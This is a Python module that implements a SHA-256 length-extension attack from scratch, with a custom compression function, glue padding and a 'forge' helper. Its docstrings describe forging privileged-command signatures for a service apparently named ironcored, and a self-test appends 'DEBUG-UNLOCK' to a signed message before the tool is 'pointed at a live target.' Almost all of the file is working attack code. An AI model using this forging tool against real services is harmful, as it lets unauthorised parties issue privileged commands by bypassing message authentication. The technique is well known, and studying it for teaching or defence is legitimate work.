#!/usr/bin/env python3
"""
A real, hand-rolled SHA-256 length-extension attack -- no hashpumpy,
no hlextend, no library black box. This is the actual mechanics:

ironcored's privileged-command signature is

    sig = SHA256(CORE_SECRET || message)

CORE_SECRET is a random, fixed-length value this attack NEVER reads,
guesses, or brute-forces. Merkle-Damgard hash functions (SHA-256, MD5,
SHA-1, ...) process a message in fixed-size blocks, carrying an
internal chaining state forward from block to block, and the final
digest they output IS that internal state at the end -- nothing is
"mixed out" of it afterwards. That means: if you already know
SHA256(X) for some X of known length, you also already know the exact
internal state SHA-256 was in immediately after processing X. You can
resume hashing from that exact state, feed it SHA-256's own required
padding for X (the "glue padding": a 0x80 byte, zero bytes, then an
8-byte big-endian bit-length -- added automatically and transparently
by any correct SHA-256 implementation, ironcored's included) followed
by any suffix bytes you choose, and get out a value equal to
SHA256(X || glue_padding(len(X)) || suffix) -- which, when
X = CORE_SECRET || message, is EXACTLY a valid signature for
message || glue_padding || suffix, without X (and therefore
CORE_SECRET) ever being known.

This module implements SHA-256's compression function from scratch
(not via hashlib) specifically so it can be resumed from an arbitrary
8-word internal state instead of only from the fixed IV -- that
resumption is the one thing stdlib `hashlib` does not expose
portably, and it's the entire mechanism of this attack.
"""
from __future__ import annotations

import struct

_K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]
_MASK = 0xFFFFFFFF


def _rotr(x, n):
    return ((x >> n) | (x << (32 - n))) & _MASK


def _compress(state, block):
    """One SHA-256 compression round over a 64-byte block, given the
    current 8-word state. Pure textbook SHA-256 -- FIPS 180-4 section
    6.2.2, nothing attack-specific here; the attack is entirely in how
    `state` gets seeded (see sha256_length_extend below)."""
    w = list(struct.unpack(">16I", block))
    for t in range(16, 64):
        s0 = _rotr(w[t - 15], 7) ^ _rotr(w[t - 15], 18) ^ (w[t - 15] >> 3)
        s1 = _rotr(w[t - 2], 17) ^ _rotr(w[t - 2], 19) ^ (w[t - 2] >> 10)
        w.append((w[t - 16] + s0 + w[t - 7] + s1) & _MASK)

    a, b, c, d, e, f, g, h = state
    for t in range(64):
        S1 = _rotr(e, 6) ^ _rotr(e, 11) ^ _rotr(e, 25)
        ch = (e & f) ^ (~e & g)
        temp1 = (h + S1 + ch + _K[t] + w[t]) & _MASK
        S0 = _rotr(a, 2) ^ _rotr(a, 13) ^ _rotr(a, 22)
        maj = (a & b) ^ (a & c) ^ (b & c)
        temp2 = (S0 + maj) & _MASK
        h, g, f, e, d, c, b, a = g, f, e, (d + temp1) & _MASK, c, b, a, (temp1 + temp2) & _MASK

    return [(x + y) & _MASK for x, y in zip(state, (a, b, c, d, e, f, g, h))]


def sha256_glue_padding(total_len: int) -> bytes:
    """The padding a correct SHA-256 implementation appends to any
    message of `total_len` bytes before compressing: one 0x80 byte,
    then zero bytes until the length is 56 (mod 64), then the original
    bit-length as a big-endian 8-byte integer. ironcored's own SHA-256
    call (via OpenSSL's EVP_Digest) adds exactly this -- nothing here
    is simulated or approximated."""
    bit_len = total_len * 8
    pad = b"\x80"
    pad += b"\x00" * ((55 - total_len) % 64)
    pad += struct.pack(">Q", bit_len)
    return pad


def sha256_length_extend(known_digest_hex: str, known_total_len: int, suffix: bytes) -> tuple[bytes, str]:
    """
    Core of the attack. Given:
      known_digest_hex  -- SHA256(X) for some X you've never seen, as hex
      known_total_len   -- len(X) (here: CORE_SECRET_LEN + len(original_message))
      suffix            -- bytes you want appended after X's own glue padding

    Returns (glue_padding, new_digest_hex) where new_digest_hex equals
    SHA256(X || glue_padding || suffix) -- computed WITHOUT ever knowing
    X. The trick: known_digest_hex IS SHA-256's internal state right
    after X was processed (Merkle-Damgard hashes output their raw
    chaining state as the digest), so we seed `_compress` with it and
    keep going, over exactly the one or two new 64-byte blocks that
    `glue_padding + suffix` occupies, using the TOTAL message length
    (known_total_len + len(glue_padding) + len(suffix)) for the FINAL
    padding SHA-256 appends after suffix -- that's what makes the
    extended message self-consistent as a real, independently-
    re-verifiable SHA-256 digest of X || glue_padding || suffix.
    """
    digest = bytes.fromhex(known_digest_hex)
    if len(digest) != 32:
        raise ValueError("expected a 32-byte (64 hex char) SHA-256 digest")
    state = list(struct.unpack(">8I", digest))

    glue = sha256_glue_padding(known_total_len)
    extended_total_len = known_total_len + len(glue) + len(suffix)

    tail = suffix + sha256_glue_padding(extended_total_len)
    if len(tail) % 64 != 0:
        raise AssertionError("tail must be a whole number of 64-byte blocks -- padding bug")

    for i in range(0, len(tail), 64):
        state = _compress(state, tail[i:i + 64])

    new_digest = struct.pack(">8I", *state)
    return glue, new_digest.hex()


def forge(known_message: bytes, known_mac_hex: str, secret_len: int, suffix: bytes):
    """
    High-level helper matching how an attacker actually thinks about
    this: "I have one valid (message, mac) pair signed under a secret
    of known length that I don't have; give me a new message + mac
    pair that will also verify, with `suffix` appended."

    Returns (forged_message_bytes, forged_mac_hex). forged_message_bytes
    is known_message + glue_padding + suffix -- the exact bytes to send
    on the wire; the server reconstructs the same glue padding itself
    when it recomputes SHA256(CORE_SECRET || forged_message_bytes), so
    this is not a shortcut or approximation, it is what makes the forged
    signature independently valid.
    """
    known_total_len = secret_len + len(known_message)
    glue, forged_mac_hex = sha256_length_extend(known_mac_hex, known_total_len, suffix)
    forged_message = known_message + glue + suffix
    return forged_message, forged_mac_hex


if __name__ == "__main__":
    # Self-test against plain hashlib, with a SECRET WE PRETEND NOT TO
    # KNOW -- proves the module's math is correct before it's ever
    # pointed at a live target.
    import hashlib
    import os

    secret = os.urandom(16)
    message = b"CORE-PING"
    real_mac = hashlib.sha256(secret + message).hexdigest()

    suffix = b"DEBUG-UNLOCK"
    forged_message, forged_mac = forge(message, real_mac, len(secret), suffix)

    check = hashlib.sha256(secret + forged_message).hexdigest()
    assert check == forged_mac, "length-extension self-test FAILED"
    assert forged_message.endswith(suffix)
    print("[+] self-test OK: forged a valid SHA256(secret||msg) signature")
    print(f"    without ever touching `secret` for the forge itself.")
    print(f"    forged message = {forged_message!r}")
    print(f"    forged mac     = {forged_mac}")
